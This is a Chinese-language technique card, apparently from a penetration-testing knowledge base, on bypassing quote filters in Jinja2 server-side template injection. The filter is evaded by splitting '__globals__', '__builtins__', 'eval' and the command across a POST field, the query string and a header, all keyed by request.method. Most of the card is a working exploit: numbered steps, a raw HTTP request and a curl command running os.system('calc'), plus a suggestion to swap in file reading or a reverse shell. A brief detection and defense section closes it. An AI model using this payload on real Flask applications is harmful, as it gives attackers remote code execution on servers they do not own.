---
id: web-python-ssti-jinja2-request-method-key-form-args-headers-slice
title: Jinja2 SSTI 引号过滤绕过：request.method 作键，form 值切片取 __globals__ 与载荷，args/header 分别提供 __builtins__/eval
type: scenario
domain: web
path: web/python/ssti
technique: jinja2-request-method-key-multi-source-payload
tags:
- ssti
- jinja2
- flask
- waf-bypass
- quote-filter
- request
- payload-smuggling
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V950
  verified_at: '2026-11-18T04:41:39+08:00'
  notes: '已对照原文与图 23-24 核对：正文一行式 PoC 实际缺 ?POST=__builtins__ 查询串与 POST: eval 请求头，图 24 的完整请求为 URL /?POST=__builtins__、头 POST: eval、body POST=__globals____import__("os").system("calc")，模板 lipsum[request.form.get(request.method)[:11]][request.args.get(request.method)][request.headers[request.method]](request.form.get(request.method)[11:])，计算器弹出；卡按图 24 还原三源载荷，切片 11 与 __globals__ 长度一致，正确。dedup 10 个 related（noecho request 参数 exec、47 字符 session 组装、长度门控 WAF、字符串拼接+__eq__、hex attr、FastAPI 路由马等）均为不同链，force 成立；无受影响版本，未设置 affected_versions。'
url: /docs/web/python/ssti/web-python-ssti-jinja2-request-method-key-form-args-headers-slice/
draft: false
kb_aliases:
- request.method 作字典键
- 无引号 SSTI
- form args header 分包载荷
- lipsum request.form 绕过
- 切片取 __globals__
---

## 一句话结论

SSTI 过滤了引号但 `request` 可用时，可把 `__globals__` 与执行载荷拼成一个 POST 表单字段的值，把 `__builtins__` 放查询串、把 `eval` 放请求头，字段名统一用 `request.method`（POST）；模板只需 `lipsum[request.form.get(request.method)[:11]][request.args.get(request.method)][request.headers[request.method]](request.form.get(request.method)[11:])`，全部敏感字符串都不出现在模板源码中，从而零引号完成命令执行。

## 原理

- Flask/Jinja2 的模板全局里有 `request` 对象；`request.form.get(key)`、`request.args.get(key)`、`request.headers[key]` 分别从表单、查询串、请求头取值。`request.method` 在 POST 请求中就是字符串 `"POST"`，可直接作为上述字典的键，因此**键名不需要引号字面量**。
- 把表单字段 `POST` 的值构造为 `__globals__` 与载荷的拼接：`__globals__` 恰好 11 个字符，`[:11]` 切出属性名，`[11:]` 切出剩余部分 `__import__("os").system("calc")`。拼法上 `__globals__` 末尾两个下划线接 `__import__` 开头两个下划线，写成 `__globals____import__...` 即可。
- 查询串里 `?POST=__builtins__` 提供第二级属性名；请求头 `POST: eval` 提供最终函数名。于是完整链为 `lipsum['__globals__']['__builtins__']['eval']('__import__("os").system("calc")')`，等价于执行任意 Python。
- 绕过本质：WAF 只在模板文本里找引号与关键字，而属性名、函数名、载荷分别藏在三个请求源中，模板里只有 `request.form.get(request.method)` 这类合法表达式与切片下标。
- 适用范围：Flask 下 `lipsum`（或 `url_for`、`get_flashed_messages`、`cycler` 等）在模板 globals 中；`request` 未被禁用。

## 触发条件

- 目标为 Flask/Jinja2 SSTI（用户输入进入 `render_template_string`/模板）。
- 引号（及常见关键字）被黑名单过滤，但 `request` 对象可用。
- 攻击者可控制 POST body、查询串和请求头（可自定义同名请求头）。
- 模板全局中存在可用的函数（如 `lipsum`）以进入 `__globals__`。

## 利用步骤

1. 确认模板注入与 `request` 可用：提交 `{{request.method}}` 应回显 `POST`。
2. 构造表单字段：字段名 `POST`，值为 `__globals____import__("os").system("calc")`（前 11 字节 `__globals__`，其余为载荷）。
3. 查询串加 `?POST=__builtins__`；请求头加 `POST: eval`。
4. 发送带 `ssti={{lipsum[request.form.get(request.method)[:11]][request.args.get(request.method)][request.headers[request.method]](request.form.get(request.method)[11:])}}` 的 POST 请求，触发命令执行。
5. 验证回显或副作用（如计算器/文件落地）；按需替换载荷为读文件、反弹 shell。

## PoC

```http
POST /?POST=__builtins__ HTTP/1.1
Host: 127.0.0.1:5000
Content-Type: application/x-www-form-urlencoded
POST: eval
Content-Length: <len>

ssti={{lipsum[request.form.get(request.method)[:11]][request.args.get(request.method)][request.headers[request.method]](request.form.get(request.method)[11:])}}&POST=__globals____import__("os").system("calc")
```

```bash
curl -s 'http://127.0.0.1:5000/?POST=__builtins__' \
  -H 'POST: eval' \
  --data-urlencode 'ssti={{lipsum[request.form.get(request.method)[:11]][request.args.get(request.method)][request.headers[request.method]](request.form.get(request.method)[11:])}}' \
  --data-urlencode 'POST=__globals____import__("os").system("calc")'
```

说明：切片边界 11 由 `__globals__` 长度决定；换用其它属性名时按实际长度调整。

## 变体与关联

- 请求源可互换：`request.cookies`、`request.values`、JSON body 等都可作为属性名/载荷的载体；键名可换成固定存在的参数名（若允许出现字符串）。
- 载荷拆分点可调整：把 `__globals__` 放 args、载荷放 form，或把执行函数名放 header，取决于各位置过滤强度。
- 关联：从请求参数取 exec 载荷的无回显链（`request['params']['shell']`）、`request.args` 拆分关键字、`session/config` 替代锚点等 SSTI 绕过卡；本质都是“把敏感字符串移出模板文本”。
- 边界：`request` 被禁、模板全局无函数可用、WAF 递归检查所有请求参数并还原拼接结果时失效。

## 检测与防御

- 检测：模板 payload 中出现 `request.form.get(request.method)`、`request.args.get(request.method)`、`request.headers[request.method]` 等“以 HTTP 方法名为键”的表达式；请求中出现与 HTTP 方法同名的自定义头（如 `POST: eval`）与同名字段/查询参数；SSTI 关键字分散在 form/args/header 三处。
- 防御：对用户输入做模板转义/沙箱渲染；禁用或限制 `request` 等全局；WAF 对同一请求的 body/query/header 联合分析并解码切片拼接；及时修补 SSTI 入口（不将用户输入当模板）。
